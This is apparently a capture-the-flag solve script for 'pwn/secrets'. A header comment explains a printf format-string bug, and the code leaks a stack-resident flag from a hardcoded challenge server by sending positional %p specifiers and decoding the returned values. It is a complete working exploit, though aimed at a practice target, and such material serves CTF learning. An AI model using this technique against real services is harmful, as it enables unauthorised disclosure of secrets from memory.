#!/usr/bin/env python3
# pwn/secrets  -  LITCTF
#
# Bug: main() reads flag.txt into a stack buffer at rbp-0x50, then does
#      printf(user_input) on a buffer at rbp-0x90  -> format string vuln.
#      The flag sits 0x40 bytes (8 qwords) above our buffer, so it starts
#      at printf positional arg %14$.  We leak it with %p and decode the
#      little-endian qwords back into ASCII.
#
# Usage: python3 solve.py            (defaults to the challenge host)
#        python3 solve.py HOST PORT
#        ./main                       (local test; needs a flag.txt present)

import socket, sys, time

HOST = sys.argv[1] if len(sys.argv) > 1 else "136.115.87.65"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 31779

# Leak qwords 14..21 (covers the full 0x40-byte flag buffer)
payload = ".".join("%%%d$p" % i for i in range(14, 22)).encode() + b"\n"

s = socket.socket()
s.settimeout(10)
s.connect((HOST, PORT))
s.sendall(payload)
time.sleep(0.5)

data = b""
try:
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        data += chunk
except socket.timeout:
    pass
s.close()

line = data.split(b"\n")[0].decode(errors="replace")
flag = b""
for tok in line.split("."):
    tok = tok.strip()
    if tok.startswith("0x"):
        v = int(tok, 16)
        flag += v.to_bytes((v.bit_length() + 7) // 8 or 1, "little")

# Trim at the closing brace if present
if b"}" in flag:
    flag = flag[: flag.index(b"}") + 1]

print("[+] raw   :", data)
print("[+] flag  :", flag.decode(errors="replace"))
